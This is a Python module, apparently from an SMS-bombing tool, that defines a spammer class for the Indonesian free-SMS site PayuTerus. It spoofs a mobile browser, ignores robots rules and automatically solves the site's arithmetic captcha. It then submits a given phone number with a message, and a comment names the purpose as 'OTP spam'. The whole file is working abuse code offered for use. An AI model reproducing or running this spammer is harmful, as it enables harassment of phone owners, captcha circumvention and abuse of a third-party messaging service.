"""
PayuTerus SMS Gratis spammer (Indonesia).
Refactored from original src/payu.py — removed module-level execution.
"""
import mechanize
from bs4 import BeautifulSoup as BS
from src.base import BaseSpammer


class PayuSpammer(BaseSpammer):
    name = "PayuTerus"
    country = "ID"

    _URL = "http://sms.payuterus.biz/alpha/"
    _HEADERS = [
        ("Connection", "keep-alive"),
        ("Pragma", "no-cache"),
        ("Cache-Control", "no-cache"),
        ("Origin", "http://sms.payuterus.biz"),
        ("Upgrade-Insecure-Requests", "1"),
        ("Content-Type", "application/x-www-form-urlencoded"),
        ("User-Agent", "Opera/9.80 (Android; Opera Mini/8.0.1807/36.1609; U; en) Presto/2.12.423 Version/12.16"),
        ("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8"),
        ("Referer", "http://sms.payuterus.biz/alpha/"),
        ("Accept-Encoding", "gzip, deflate"),
        ("Accept-Language", "id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7"),
    ]

    # PayuTerus requires a message — default for OTP spam
    message = "Test OTP"

    def _build_browser(self) -> mechanize.Browser:
        br = mechanize.Browser()
        br.set_handle_equiv(True)
        br.set_handle_gzip(True)
        br.set_handle_redirect(True)
        br.set_handle_referer(True)
        br.set_handle_robots(False)
        br.set_handle_refresh(mechanize._http.HTTPRefreshProcessor(), max_time=1)
        br.addheaders = self._HEADERS
        return br

    def send(self, phone: str) -> bool:
        try:
            br = self._build_browser()
            bs = BS(br.open(self._URL), features="html.parser")
            spans = [s.text for s in bs.find_all("span")]
            capt = int(str(spans)[2]) + int(str(spans)[6])
            br.select_form(nr=0)
            br.form["nohp"] = phone
            br.form["pesan"] = self.message
            br.form["captcha"] = str(capt)
            result = br.submit().read()
            return b"SMS Gratis Telah Dikirim" in result
        except Exception:
            return False
